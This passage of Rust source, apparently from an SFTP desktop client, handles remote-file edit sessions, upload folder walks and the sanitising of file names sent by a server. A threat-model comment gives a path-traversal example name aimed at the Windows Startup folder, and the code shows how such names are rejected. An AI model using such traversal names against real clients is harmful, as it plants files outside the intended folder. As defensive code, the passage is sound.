    // copy is deleted). The second used to end the first after its caller
    // had handed the first copy to an editor - whose saves then went nowhere.
    // An earlier edit that is no longer usable (its copy is gone) is ended.
    let watch = EditWatch {
        session_id,
        watcher: Some(watcher),
        sync: sync.clone(),
    };
    if let Err(open) = edit_registry.insert_unless_live(key, watch, edit_is_usable) {
        return reuse_open_edit(&open, &remote);
    }
    tauri::async_runtime::spawn(periodic_rescan(Arc::downgrade(&sync), EDIT_RESCAN_EVERY));

    Ok(serde_json::json!({
        "ok": true, "localPath": local_str, "remote": remote, "editId": edit_id,
    }))
}

/// Whether an open edit can be handed to another open of the same file: not
/// ended, and its staged copy still there.
fn edit_is_usable(open: &EditSync) -> bool {
    !open.is_stopped() && open.staged.path().exists()
}

/// The `sftp_open_for_edit` result for an edit that was already open.
fn reused_edit(open: &EditSync, remote: &str) -> serde_json::Value {
    serde_json::json!({
        "ok": true,
        "localPath": open.staged.path().display().to_string(),
        "remote": remote,
        "editId": open.edit_id,
        "reused": true,
    })
}

/// [`reused_edit`] - unless a "Stop editing" is deciding about that edit now
/// (it waits up to 10 s for a running upload, then hashes the copy): it could
/// end the edit and delete the copy right after this open handed it to an
/// editor, and that editor's saves would go nowhere. Refused then, with what
/// to do.
fn reuse_open_edit(open: &EditSync, remote: &str) -> CmdResult<serde_json::Value> {
    if open.is_closing() {
        return Err(CmdError(format!(
            "{} is being closed - try again when it has stopped.",
            open.display_name()
        )));
    }
    Ok(reused_edit(open, remote))
}

/// The file watcher of an edit: a save of the staged copy (or a rescan the
/// watcher asks for) reaches `sync`.
fn edit_watcher(
    sync: &Arc<EditSync>,
    local: &std::path::Path,
) -> CmdResult<notify::RecommendedWatcher> {
    let staged_name = local
        .file_name()
        .map(|n| n.to_os_string())
        .unwrap_or_default();
    let sync_for_watch = sync.clone();
    let mut watcher =
        notify::recommended_watcher(move |res: Result<notify::Event, notify::Error>| {
            if sync_for_watch.is_stopped() {
                return;
            }
            let verdict = match watch_verdict(res, &staged_name) {
                Ok(WatchVerdict::Unrelated) => return,
                Ok(verdict) => verdict,
                Err(e) => {
                    // Not a save, but not to be hidden either: a watcher that
                    // has died would otherwise look like "no saves happened".
                    log::warn!(
                        "[sshspan-sftp] file watcher error while editing {} on {}: {e}",
                        sync_for_watch.remote,
                        sync_for_watch.session_id
                    );
                    return;
                }
            };
            // The staged file deliberately stays for the life of the edit
            // session: deleting a path a third-party editor may hold open
            // makes editors recreate an empty/stale buffer on the next save -
            // clobbering the remote file. Cleanup happens on session close,
            // vault lock/teardown (EditRegistry::stop*), explicit
            // sftp_close_edit, or the 24h stale prune.
            let sync = sync_for_watch.clone();
            tauri::async_runtime::spawn(sync.react(verdict));
        })
        .map_err(|e| CmdError(e.to_string()))?;

    // Watch the staging DIRECTORY (see `is_edit_trigger`): a watch on the file
    // itself dies with the inode when an editor saves by renaming over it.
    let watch_dir = local
        .parent()
        .ok_or_else(|| CmdError("Staged file has no directory.".into()))?;
    watcher
        .watch(watch_dir, notify::RecursiveMode::NonRecursive)
        .map_err(|e| CmdError(e.to_string()))?;
    Ok(watcher)
}

/// Settle a conflict an `sftp-edit-sync` event reported (`conflict: true`):
/// `action` "overwrite" uploads the local copy over the server's version,
/// "reload" replaces the local copy with the server's version. Either way the
/// session then agrees with the server again (a new baseline). `conflict_id`
/// is the event's `conflictId`: only the newest pending conflict of the
/// session can be settled, and when the server changed again since that
/// event, nothing is uploaded and the result is a fresh conflict event (see
/// [`EditSync::resolve`]).
#[tauri::command]
pub async fn sftp_edit_resolve(
    app: AppHandle,
    edit_id: String,
    conflict_id: String,
    action: String,
) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    let action = EditResolution::parse(&action).map_err(CmdError)?;
    let sync = app
        .state::<EditRegistry>()
        .find(&edit_id)
        .ok_or_else(|| CmdError(EDIT_SESSION_ENDED.into()))?;
    sync.resolve(&conflict_id, action).await.map_err(CmdError)
}

/// What opening a remote file for editing staged locally.
struct StagedEdit {
    /// The remote file as of the download: what later saves are compared with.
    baseline: RemoteStamp,
    /// Its permission bits, put back on the file a save replaces.
    mode: Option<u32>,
    /// The path a save writes: `remote` with symbolic links resolved.
    target: String,
    /// SHA-256 of what was downloaded (the content the server holds).
    synced: Option<String>,
}

/// Download `remote` into `local` for editing and record what the session
/// needs to know about it. Everything comes from the download itself: the
/// mode bits a save must put back (a rename gives the new file a fresh
/// inode), the baseline a save is compared with (the STAT the download was
/// based on, taken BEFORE its first read - it used to be a separate STAT
/// whose failure was swallowed, leaving no baseline), and the SHA-256 of the
/// bytes it wrote. The path a save writes is `remote` with symbolic links
/// resolved, so editing through a link updates the file it points at.
async fn stage_for_edit(
    sftp: &crate::sftp::session::SftpSession,
    remote: &str,
    local: &std::path::Path,
) -> Result<StagedEdit, String> {
    let target = sftp
        .canonicalize(remote)
        .await
        .unwrap_or_else(|_| remote.to_string());
    let downloaded = download_to_hashed(sftp, remote, &local.display().to_string())
        .await
        .map_err(|e| e.0)?;
    Ok(StagedEdit {
        baseline: downloaded.stamp,
        mode: downloaded.mode,
        target,
        synced: Some(downloaded.sha256),
    })
}

/// How often an open edit looks at its staged copy again on its own.
const EDIT_RESCAN_EVERY: std::time::Duration = std::time::Duration::from_secs(30);

/// Look at the staged copy again every `every` while the edit is open, as if
/// the watcher had asked for a rescan: the copy is hashed and compared with
/// what the server holds (cheap - nothing is sent when nothing changed). This
/// is what catches a save whose watcher events were lost on Windows, where
/// notify's backend reports no overflow (on Linux and macOS the overflow
/// itself triggers the same rescan). A rescan tries only content that has
/// been neither synced nor tried (see [`EditSync::on_change`]). Ends with the
/// edit - and holds it only weakly between looks, so an ended edit does not
/// keep its SFTP session alive until the next one.
async fn periodic_rescan(sync: std::sync::Weak<EditSync>, every: std::time::Duration) {
    loop {
        tokio::time::sleep(every).await;
        let Some(sync) = sync.upgrade() else {
            return;
        };
        if sync.is_stopped() {
            return;
        }
        sync.react(WatchVerdict::Rescan).await;
    }
}

/// How long "Stop editing" waits for an upload of the file that is running.
const EDIT_CLOSE_UPLOAD_WAIT: std::time::Duration = std::time::Duration::from_secs(10);

/// Stop the edit watch for a (session, remote path) pair and discard the
/// staged copy - unless the copy holds something the server does not have.
/// It used to be deleted whatever it held: a save still inside the debounce
/// or mid-upload, one that failed or was held back as a conflict, or one
/// whose watcher event was lost (only the 30 s rescan would have found it)
/// was gone without a word. Without `force` an upload of the file that is
/// running is waited for first (10 s at most); then a copy with changes the
/// server does not have - or one that cannot be checked - closes nothing,
/// and the answer
/// `{ ok: false, unsynced: true, error }` asks the user. `force` closes at
/// once, as before.
#[tauri::command]
pub async fn sftp_close_edit(
    app: AppHandle,
    session_id: String,
    remote: String,
    force: Option<bool>,
) -> CmdResult<serde_json::Value> {
    let key = format!("{session_id}:{remote}");
    close_edit_in(
        &app.state::<EditRegistry>(),
        &key,
        force.unwrap_or(false),
        EDIT_CLOSE_UPLOAD_WAIT,
    )
    .await
}

/// [`sftp_close_edit`] without the `AppHandle`: `key` is
/// `{sessionId}:{remote}`, `upload_wait` how long a running upload is waited
/// for. While it waits and decides, the edit is marked as being closed
/// ([`ClosingMark`]) and not handed to another open; an answer that keeps
/// the edit (`unsynced`) clears the mark. Accepted races: a save that lands
/// in the instant between the check and the close is not seen (the same as
/// the check-then-upload of a save), and neither is an open that took the
/// edit in the instant before the mark was set.
async fn close_edit_in(
    registry: &EditRegistry,
    key: &str,
    force: bool,
    upload_wait: std::time::Duration,
) -> CmdResult<serde_json::Value> {
    let closed = serde_json::json!({ "ok": true });
    if force {
        registry.stop(key);
        return Ok(closed);
    }
    let Some(sync) = registry.live_for_key(key) else {
        return Ok(closed);
    };
    let name = sync.display_name().to_string();
    // Not handed to another open while this decides; the mark goes when
    // this ends - the edit closed, or kept with a question.
    let _closing = ClosingMark::set(&sync);
    // The edit's turn: an upload (or a Reload) running now finishes first,
    // and none starts while this decides.
    let Ok(_turn) = tokio::time::timeout(upload_wait, sync.upload_lock.lock()).await else {
        return Ok(edit_kept(format!(
            "{name} is still being uploaded. Stop editing and lose any changes that do not \
             reach the server?"
        )));
    };
    match sync.unsynced_changes().await {
        Ok(false) => {
            registry.stop_if_same(key, &sync);
            Ok(closed)
        }
        Ok(true) => Ok(edit_kept(format!(
            "{name} has changes that are not on the server. Stop editing and lose them?"
        ))),
        Err(why) => Ok(edit_kept(format!(
            "Could not tell whether the server has everything in {name} ({why}). Stop editing \
             and lose any changes that are not on it?"
        ))),
    }
}

/// What a "Stop editing" that closed nothing answers: the local copy holds -
/// or may hold - changes the server does not have, and `question` asks the
/// user whether to lose them (`force`).
fn edit_kept(question: String) -> serde_json::Value {
    serde_json::json!({ "ok": false, "unsynced": true, "error": question })
}

/// Marks an edit as being closed for as long as it lives: a "Stop editing"
/// waiting for the edit's turn and hashing its copy ([`close_edit_in`]). An
/// answer that keeps the edit open (`unsynced`) drops it, so the edit is
/// handed out again; so does a close whose caller went away.
struct ClosingMark<'a>(&'a EditSync);

impl<'a> ClosingMark<'a> {
    fn set(sync: &'a EditSync) -> Self {
        sync.closing.fetch_add(1, Ordering::SeqCst);
        Self(sync)
    }
}

impl Drop for ClosingMark<'_> {
    fn drop(&mut self) {
        self.0.closing.fetch_sub(1, Ordering::SeqCst);
    }
}

/// Close the SFTP subsystem for a session (also stops edit watches).
#[tauri::command]
pub fn sftp_close(app: AppHandle, session_id: String) -> CmdResult<serde_json::Value> {
    app.state::<EditRegistry>()
        .stop_all_for_session(&session_id);
    app.state::<SftpRegistry>().remove(&session_id);
    Ok(serde_json::json!({ "ok": true }))
}

// ─── transfer queue ────────────────────────────────────────────────────────

use crate::sftp::leave_out::LeaveOut;
use crate::sftp::queue::{
    self as tfq, clear_finished as q_clear, emit_queue, JobKind, OnExists, QueuedItem,
};

/// Why the name that the user typed for a file cannot be one, where the job writes it: the
/// rules for the names of downloads, and on a server only that it is a name.
pub(crate) fn name_refusal(kind: JobKind, name: &str) -> Option<String> {
    let is_one = match kind {
        JobKind::Download => is_plain_local_name(name),
        _ => !matches!(name, "" | "." | "..") && !name.contains(['/', '\0']),
    };
    (!is_one).then(|| match name {
        "" => "Type a name.".to_string(),
        _ => format!("{name:?} cannot be used as a file name."),
    })
}

/// Expand one picked local path into upload jobs - a file becomes one, a
/// folder is walked - and say what was left out, and why: the item's
/// warnings. A pick of which nothing at all can be uploaded (a link to a
/// folder, a special file, a link to a protected file) is an error, as for a
/// download; the protected files a folder upload skips are warnings (both
/// used to be only logged, the pick reported as queued with nothing added).
///
/// Symlink-aware and cycle-breaking: the walk only ever enters REAL folders.
/// A link to a folder (or a Windows junction) is never followed - following
/// one can loop (`ln -s .. up`) - and a link to a FILE is uploaded by
/// following it exactly one level (File::open resolves it; no recursion, no
/// cycle) once its target passed the read rules.
///
/// Cheap per file: the pick itself passed the full read rules (the caller),
/// every folder below it is a real folder - so its resolved path is its
/// parent's plus its name - and is checked once, and a file is judged by its
/// folder's resolved path plus its own name, without touching the disk. Only
/// a linked file is resolved, because it is followed.
fn expand_upload<'a>(
    local: &std::path::Path,
    remote: &str,
    ctx: &'a ItemCtx,
    sensitive: &'a SensitiveLocations,
) -> Result<UploadWalk<'a>, String> {
    let mut walk = UploadWalk {
        ctx,
        sensitive,
        jobs: Vec::new(),
        folders: Vec::new(),
        notes: Notes::default(),
        left_out: 0,
    };
    walk.pick(local, remote)?;
    Ok(walk)
}

/// A folder of an upload or a "Send to" with no file to send in it or below it: its path here, or
/// on the server that it comes from, and the one on the server. The queue has only files, and these
/// make the folders above them.
type LoneFolder = (String, String);

/// One upload pick being expanded (see [`expand_upload`]).
struct UploadWalk<'a> {
    ctx: &'a ItemCtx,
    sensitive: &'a SensitiveLocations,
    jobs: Vec<QueuedItem>,
    /// Those above others come first.
    folders: Vec<LoneFolder>,
    notes: Notes,
    left_out: usize,
}

impl UploadWalk<'_> {
    /// The picked path itself; `Err` when nothing of it can be uploaded.
    fn pick(&mut self, local: &std::path::Path, remote: &str) -> Result<(), String> {
        // symlink_metadata (lstat): classifies the pick itself, never follows.
        match std::fs::symlink_metadata(local) {
            Ok(md) if md.is_symlink() => self.follow_link(local, remote),
            Ok(md) if md.is_dir() => {
                self.folder(local, remote);
                Ok(())
            }
            // The caller checked the pick with the full read rules.
            Ok(md) if md.is_file() => {
                self.jobs.push(self.ctx.upload(local, remote, md.len()));
                Ok(())
            }
            Ok(_) => Err("it is not a regular file or folder".to_string()),
            Err(e) => Err(format!("it could not be read ({e})")),
        }
    }

    /// Walk the real folder `root`. Iterative on purpose: an explicit stack
    /// has no recursion depth to overflow.
    fn folder(&mut self, root: &std::path::Path, remote: &str) {
        let resolved = canonical(root).unwrap_or_else(|_| root.to_path_buf());
        // Each folder that was read, the place of the one above it, and whether a file goes there.
        let mut read: Vec<(LoneFolder, Option<usize>, bool)> = Vec::new();
        let mut stack = vec![(root.to_path_buf(), resolved, remote.to_string(), None)];
        while let Some((dir, dir_resolved, dir_remote, above)) = stack.pop() {
            if let Some(why) = self.sensitive.folder_read_refusal(&dir, &dir_resolved) {
                self.notes.push(format!(
                    "skipped {} and everything in it: {why}",
                    dir.display()
                ));
                continue;
            }
            let entries = match std::fs::read_dir(&dir) {
                Ok(entries) => entries,
                Err(e) => {
                    self.skip(&dir, &format!("it could not be read ({e})"));
                    continue;
                }
            };
            let (at, files) = (read.len(), self.jobs.len());
            for entry in entries {
                let entry = match entry {
                    Ok(entry) => entry,
                    Err(e) => {
                        self.skip(&dir, &format!("an entry in it could not be read ({e})"));
                        continue;
                    }
                };
                let (path, name) = (entry.path(), entry.file_name());
                if self.ctx.leave_out.has(&name.to_string_lossy()) {
                    self.left_out += 1;
                    continue;
                }
                let child_remote = join_remote(&dir_remote, &name.to_string_lossy());
                // DirEntry::file_type does not follow a link.
                match entry.file_type() {
                    Ok(kind) if kind.is_symlink() => {
                        if let Err(why) = self.follow_link(&path, &child_remote) {
                            self.skip(&path, &why);
                        }
                    }
                    // Two such names can be the same as text. The files in it cannot be sent
                    // either: their jobs have the path as text, which leads nowhere.
                    Ok(kind) if kind.is_dir() && name.to_str().is_none() => {
                        self.notes.push(format!(
                            "skipped {} and everything in it: its name cannot be sent",
                            path.display()
                        ));
                    }
                    Ok(kind) if kind.is_dir() => {
                        stack.push((path, dir_resolved.join(&name), child_remote, Some(at)));
                    }
                    Ok(kind) if kind.is_file() => {
                        self.file(&entry, &dir_resolved.join(&name), &child_remote);
                    }
                    Ok(_) => self.skip(&path, "it is not a regular file or folder"),
                    Err(e) => self.skip(&path, &format!("it could not be read ({e})")),
                }
            }
            let folder = (dir.display().to_string(), dir_remote);
            read.push((folder, above, self.jobs.len() > files));
        }
        for at in (0..read.len()).rev() {
            if let (_, Some(above), true) = read[at] {
                read[above].2 = true;
            }
        }
        let lone = read.into_iter().filter(|(_, _, has_file)| !has_file);
        self.folders.extend(lone.map(|(folder, _, _)| folder));
    }

    /// A regular file met by the walk; `resolved` is its folder's resolved
    /// path plus its name.
    fn file(&mut self, entry: &std::fs::DirEntry, resolved: &std::path::Path, remote: &str) {
        let path = entry.path();
        if let Some(why) = self
            .sensitive
            .path_refusal(&path, resolved, LocalAccess::Read)
        {
            self.skip(&path, why);
            return;
        }
        match entry.metadata() {
            Ok(md) => self.jobs.push(self.ctx.upload(&path, remote, md.len())),
            Err(e) => self.skip(&path, &format!("it could not be read ({e})")),
        }
    }

    /// A link - the pick, or met by the walk: followed one level to a file
    /// whose target may be read. `Err` says why it is not uploaded.
    fn follow_link(&mut self, path: &std::path::Path, remote: &str) -> Result<(), String> {
        match std::fs::metadata(path) {
            Ok(target) if target.is_file() => match protected_upload_source(path, self.sensitive) {
                Some(why) => Err(format!(
                    "it links to a file that cannot be uploaded ({why})"
                )),
                None => {
                    self.jobs.push(self.ctx.upload(path, remote, target.len()));
                    Ok(())
                }
            },
            Ok(target) if target.is_dir() => Err(
                "it is a link to a folder (a symbolic link or junction), and links to folders \
                 are not followed - pick the folder it points to instead"
                    .to_string(),
            ),
            Ok(_) => Err("it links to something that is not a regular file".to_string()),
            Err(e) => Err(format!("it is a link whose target cannot be read ({e})")),
        }
    }

    fn skip(&mut self, path: &std::path::Path, why: &str) {
        log::warn!("[sshspan-sftp] upload: skipping {}: {why}", path.display());
        self.notes
            .push(format!("skipped {}: {why}", path.display()));
    }
}

/// Length in UTF-16 code units (the Windows file-name limit's unit). Chars
/// outside the BMP count as two, matching Win32 behavior.
fn sanitized_len_utf16(s: &str) -> usize {
    s.chars().map(|c| c.len_utf16()).sum()
}

/// Sanitize a single remote-supplied file name for use as a local file name
/// on the destination filesystem. Returns `None` for names that must be
/// skipped entirely (they signal a hostile or broken server, not a file we
/// can safely materialize).
///
/// Threat model: a malicious/compromised SFTP server controls ReadDir entry
/// names verbatim. A name containing separators, `..` segments, drive
/// letters, or Windows device names must never reach `Path::join`, or the
/// queued download would write outside the user-chosen destination
/// (e.g. `../../Windows/Start Menu/Programs/Startup/x.exe`).
///
/// Policy (input → action):
/// - `/`, `\` anywhere → reject: the name is a path, not a file name, and
///   flattening it would silently materialize a file the user can't match
///   back to what the server listed.
/// - Any `..` path segment (`..`, `a/../b`, `a/..`), or leading `..`-free
///   but dot-only names like `....` (Windows strips trailing dots, so
///   `....` would land as `..`) → reject.
/// - Drive-letter prefixes (`C:`, `C:\evil`, `c:relative`) → reject: on
///   Windows `join` with such a name discards the base directory entirely.
/// - Absolute-path prefixes (`/etc`, `\\server\share`) → reject.
/// - A NUL byte → reject: C APIs see a shorter name than the server listed.
/// - Windows reserved device names - CON, PRN, AUX, NUL, CONIN$, CONOUT$,
///   COM0-9, LPT0-9 and COM/LPT with a superscript ¹ ² ³ - case-insensitive,
///   with or without extension (`CON.exe`, `NUL.txt`) → reject: creating
///   them redirects to a device or fails unpredictably.
/// - Empty / whitespace-only → reject.
/// - Windows-invalid characters `:*?"<>|` → sanitize to `_` (same mapping
///   as [`crate::sftp::sanitize_stage_base`], kept inline so the queue path
///   has no hidden coupling to the staging code).
/// - Trailing dots or spaces → strip (Windows would drop them anyway, but
///   the local name then differs from the remote one, so do it explicitly),
///   and any other trailing whitespace with them.
/// - Result empty after sanitization → reject.
///
/// Idempotent: a name it returns comes back unchanged from a second pass
/// (the plain-name check relies on that).
fn sanitize_remote_name(name: &str) -> Option<String> {
    let trimmed = name.trim();
    if trimmed.is_empty() {
        return None;
    }
    // Reject anything that carries path structure. `Path::is_absolute` alone
    // misses `C:relative` and `\\server`, so separators and drive letters are
    // checked explicitly.
    if trimmed.contains('/') || trimmed.contains('\\') || trimmed.contains('\0') {
        return None;
    }
    // Drive letter: exactly one ASCII alpha followed by ':', at the start.
    let bytes = trimmed.as_bytes();
    if bytes.len() >= 2 && bytes[1] == b':' && bytes[0].is_ascii_alphabetic() {
        return None;
    }
    // Dot-only names (`..`, `....`): Windows strips trailing dots, so these
    // collapse to `.`/`..` on disk and become traversal components. Reject.
    // `a..b` is a legal (if odd) name and stays.
    if trimmed.chars().all(|c| c == '.') {
        return None;
    }
    // NTFS/ReFS component limit is 255 UTF-16 units; longer names cannot be
    // created locally, so the job would just fail at write time anyway.
    if sanitized_len_utf16(trimmed) > 255 {
        return None;
    }
    let mut sanitized: String = trimmed
        .chars()
        .map(|c| match c {
            ':' | '*' | '?' | '"' | '<' | '>' | '|' => '_',
            // Control characters are invalid in Windows file names.
            c if (c as u32) < 0x20 => '_',
            _ => c,
        })
        .collect();
    // Trailing dots/spaces are stripped by Win32; strip here so the queue's
    // path and the file on disk agree. Any other trailing whitespace goes
    // too, as `trim` above would take it on a second pass: the sanitizer is
    // idempotent (its output passes the plain-name check of
    // `derived_local_refusal`), where `notes\u{3000}.` used to become
    // `notes\u{3000}` - and then be refused as not a plain name.
    while sanitized
        .chars()
        .next_back()
        .is_some_and(|c| c == '.' || c.is_whitespace())
    {
        sanitized.pop();
    }
    if sanitized.is_empty() || sanitized.chars().all(|c| c == '.') {
        return None;
    }
    // Windows reserved device names, with or without an extension: `CON`,
    // `con.txt`, `NUL.tar.gz`, `CONIN$`, `COM¹.log`.
    let stem = sanitized.split('.').next().unwrap_or("").to_uppercase();
    if is_reserved_device_name(&stem) {
        return None;
    }
    Some(sanitized)
}

/// Whether `stem` (upper case) is a Windows device name: CON, PRN, AUX, NUL,
/// CONIN$, CONOUT$, and COM or LPT followed by one digit 0-9 or a superscript
/// ¹ ² ³ (all reserved by Win32 path handling).
fn is_reserved_device_name(stem: &str) -> bool {
    if matches!(stem, "CON" | "PRN" | "AUX" | "NUL" | "CONIN$" | "CONOUT$") {
        return true;
    }
    let Some(rest) = stem
        .strip_prefix("COM")
        .or_else(|| stem.strip_prefix("LPT"))
    else {
        return false;
    };
    let mut chars = rest.chars();
    matches!(
        (chars.next(), chars.next()),
        (Some('0'..='9' | '\u{b9}' | '\u{b2}' | '\u{b3}'), None)
    )
}

/// Join a sanitized remote name under `dir` and verify the result stays under
/// the canonical destination `root`. Returns `None` (caller skips the entry)
/// when the join would escape - the belt-and-braces check behind
/// [`sanitize_remote_name`], so even a missed sanitization case cannot queue
/// an out-of-root write.
fn safe_join_under(root: &std::path::Path, dir: &std::path::Path, name: &str) -> Option<PathBuf> {
    let name = sanitize_remote_name(name)?;
    let joined = dir.join(&name);
    // Structural check: every component the join added must be normal. A
    // `..` segment, drive-letter prefix, or root prefix inserted by a future
    // sanitizer regression shows up here as a non-normal component.
    let mut components = joined.components();
    for expected in dir.components() {
        match components.next() {
            Some(actual) if actual == expected => {}
            _ => return None,
        }
    }
    if !components.all(|c| matches!(c, std::path::Component::Normal(_))) {
        return None;
    }
    // Containment: the result must stay under the canonical destination root
    // (`dir` itself is root or a canonicalized descendant of it).
    if !joined.starts_with(root) {
        return None;
    }
    Some(joined)
}

// ─── recursive remote walks ────────────────────────────────────────────────

/// What a recursive walk needs to know about a directory entry.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum EntryKind {
    File,
    Dir,
    /// A symbolic link. Walks never follow one: it can point at an ancestor
    /// (an endless loop), outside the tree, or at nothing.
    Symlink,
    /// A FIFO, socket or device. Reading one can block forever, so
    /// downloads leave it alone.
    Other,
    /// The server did not say what this is and asking could not settle it
    /// (see [`classify_untyped`]). Never guessed: walks leave it alone and
    /// say so.
    Unknown,
}

/// One entry of a remote directory listing, reduced to what the walks need.
#[derive(Debug, Clone, PartialEq)]
struct ListedEntry {
    name: String,
    kind: EntryKind,
    size: u64,
    mtime: Option<u32>,
    /// For an [`EntryKind::Unknown`] entry: what failed when its type was
    /// asked for (shown in the walk's notes).
    why: Option<String>,
}

/// Classify an entry from the attributes its directory listing carried.
/// `None` means the listing did not say, so the caller has to ask. SFTP's
/// READDIR reports `lstat`-derived attributes (see [`SftpEntry`]), so a
/// symlink is a symlink here - no per-entry stat needed, and a dangling one
/// cannot fail the walk the way the old STAT-based classification did.
fn classify_attrs(md: &russh_sftp::protocol::FileAttributes) -> Option<EntryKind> {
    use russh_sftp::protocol::FileType;
    let mode = md.permissions?;
    // 0o170000 is S_IFMT, the file-type bits. Permission bits WITHOUT any
    // type bits (a bare 0o644) say nothing about what the entry is: it used
    // to be taken for a file, which gave folders a file's mode in a
    // recursive chmod and made a link look like something to change.
    if mode & 0o170000 == 0 {
        return None;
    }
    Some(match md.file_type() {
        FileType::Dir => EntryKind::Dir,
        FileType::Symlink => EntryKind::Symlink,
        FileType::File => EntryKind::File,
        FileType::Other => EntryKind::Other,
    })
}

/// List one remote directory for a walk, classified from the listing itself.
/// Only an entry whose listing carried no file type costs extra round trips
/// (see [`classify_untyped`]); one whose type cannot be settled that way
/// (its LSTAT fails, say) is `Unknown` - left alone by every walk - and
/// carries the reason.
async fn list_remote_dir(
    sftp: &crate::sftp::session::SftpSession,
    dir: &str,
) -> Result<Vec<ListedEntry>, String> {
    let entries = sftp.read_dir(dir).await.map_err(sftp_error_detail)?;
    let mut out = Vec::new();
    // The folder's own REALPATH, asked for once for all its entries.
    let mut parent = RealFolder::default();
    for entry in entries {
        let name = entry.file_name();
        if name == "." || name == ".." {
            continue;
        }
        let md = entry.metadata();
        let (kind, why) = match classify_attrs(&md) {
            Some(kind) => (kind, None),
            None => {
                let path = join_remote(dir, &name);
                let untyped = classify_untyped_in(sftp, &path, &mut parent).await;
                (untyped.kind, untyped.why)
            }
        };
        out.push(ListedEntry {
            name,
            kind,
            size: md.size.unwrap_or(0),
            mtime: md.mtime,
            why,
        });
    }
    Ok(out)
}

/// What [`classify_untyped`] found out about an entry.
struct Untyped {
    kind: EntryKind,
    /// For `Unknown`: what failed.
    why: Option<String>,
    /// READLINK said "not a link", or it resolves to itself: whatever it is,
    /// it is not a symbolic link.
    not_a_link: bool,
}

/// The kind of an entry whose listing carried no file type: LSTAT first; if
/// the server leaves the type out there as well, READLINK (walks never follow
/// a link) and opening it as a folder (a folder or a file). Opening FOLLOWS a
/// link, and READLINK does not always settle it - OpenSSH answers a non-link
/// with BAD_MESSAGE, but other servers answer "failure" or "unsupported" for
/// a link as well (one that said "failure" had a link walked as a folder:
/// downloaded, chmod'ed and deleted through). So an entry counts as a folder
/// only when it also resolves to itself (see [`resolves_to_itself`]), and as
/// a file only when READLINK said "not a link" or it resolves to itself; one
/// that resolves elsewhere is a link. Whatever cannot be settled - LSTAT
/// refused or the entry gone, REALPATH failing, the folder probe refused -
/// is `Unknown`: left alone, never guessed, and returned with what failed.
async fn classify_untyped(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
) -> (EntryKind, Option<String>) {
    let untyped = classify_untyped_in(sftp, path, &mut RealFolder::default()).await;
    (untyped.kind, untyped.why)
}

/// [`classify_untyped`], with what it found out; the REALPATH of the folder
/// `path` is in is kept in `parent` for the next entry of that folder.
async fn classify_untyped_in(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
    parent: &mut RealFolder,
) -> Untyped {
    let settled = |kind, not_a_link| Untyped {
        kind,
        why: None,
        not_a_link,
    };
    let unknown = |why, not_a_link| Untyped {
        kind: EntryKind::Unknown,
        why: Some(why),
        not_a_link,
    };
    match sftp.symlink_metadata(path).await {
        Ok(lstat) => {
            if let Some(kind) = classify_attrs(&lstat) {
                return settled(kind, kind != EntryKind::Symlink);
            }
        }
        Err(e) => return unknown(format!("LSTAT failed: {}", sftp_error_detail(e)), false),
    }
    let readlink_says_no = match sftp.read_link(path).await {
        Ok(_) => return settled(EntryKind::Symlink, false),
        Err(e) => readlink_says_not_a_link(&e),
    };
    if !readlink_says_no {
        match resolves_to_itself(sftp, path, parent).await {
            Ok(true) => {}
            Ok(false) => return settled(EntryKind::Symlink, false),
            Err(why) => return unknown(why, false),
        }
    }
    // Not a link, from here on.
    let outcome = sftp.read_dir(path).await.map(drop);
    let why = outcome.as_ref().err().map(|e| {
        format!(
            "opening it as a folder failed: {}",
            sftp_error_detail(e.clone())
        )
    });
    match folder_probe_kind(outcome) {
        // Checked above when READLINK did not settle it.
        EntryKind::Dir if readlink_says_no => match resolves_to_itself(sftp, path, parent).await {
            Ok(true) => settled(EntryKind::Dir, true),
            Ok(false) => settled(EntryKind::Symlink, false),
            Err(why) => unknown(why, true),
        },
        EntryKind::Unknown => Untyped {
            kind: EntryKind::Unknown,
            why,
            not_a_link: true,
        },
        kind => settled(kind, true),
    }
}

/// A folder and its REALPATH, kept for the next entry of the same folder.
#[derive(Default)]
struct RealFolder(Option<(String, String)>);

/// Whether `path` is the entry it names and not a link to something else:
/// REALPATH of `path` is REALPATH of its folder plus its name. (Opening a
/// link as a folder follows it, so that alone cannot tell.) This relies on
/// REALPATH resolving links, as OpenSSH's realpath(3) does; a server whose
/// REALPATH only tidies the text cannot be told apart this way. `Err` says
/// why it could not be checked. The folder's REALPATH is kept in `parent`:
/// one round trip per folder, not per entry.
async fn resolves_to_itself(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
    parent: &mut RealFolder,
) -> Result<bool, String> {
    let trimmed = path.trim_end_matches('/');
    let (folder, name) = trimmed
        .rsplit_once('/')
        .filter(|(_, name)| !name.is_empty() && *name != "." && *name != "..")
        .ok_or_else(|| format!("{path} is not a name in a folder"))?;
    let folder = if folder.is_empty() { "/" } else { folder };
    let real = |p: &str| {
        let p = p.to_string();
        async move {
            sftp.canonicalize(p.clone())
                .await
                .map_err(|e| format!("REALPATH {p} failed: {}", sftp_error_detail(e)))
        }
    };
    let folder_real = match &parent.0 {
        Some((known, real)) if known == folder => real.clone(),
        _ => {
            let folder_real = real(folder).await?;
            parent.0 = Some((folder.to_string(), folder_real.clone()));
            folder_real
        }
    };
    let real_path = real(trimmed).await?;
    Ok(real_path == join_remote(&folder_real, name))
}

/// The attributes of `path` as LSTAT reports them - a file this app wrote and
/// is about to rename or continue - provided it is a REGULAR file. A symbolic
/// link is refused above all (STAT, which follows links, used to be asked: a
/// temp file swapped for a link was renamed over the user's file). On a
/// server that leaves the type bits out, READLINK, REALPATH and a folder
/// probe tell a link or a folder apart (see [`classify_untyped`]).
///
/// `written`: the bytes this app just wrote to it, if it did. A server that
/// answers the folder probe on a file with something other than "no such
/// file" / "failure" (permission denied, say) cannot tell a file from a
/// folder that way - every upload there failed. Such an entry is accepted
/// when it is known not to be a link and LSTAT reports exactly `written`
/// bytes: only a positive sign of a link or a folder refuses it.
pub(crate) async fn regular_file_attrs(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
    written: Option<u64>,
) -> Result<russh_sftp::protocol::FileAttributes, String> {
    let md = sftp
        .symlink_metadata(path)
        .await
        .map_err(|e| format!("{path} could not be checked ({})", sftp_error_detail(e)))?;
    if_regular_file(sftp, path, md, written).await
}

/// [`regular_file_attrs`] for attributes `md` that LSTAT has just reported.
pub(crate) async fn if_regular_file(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
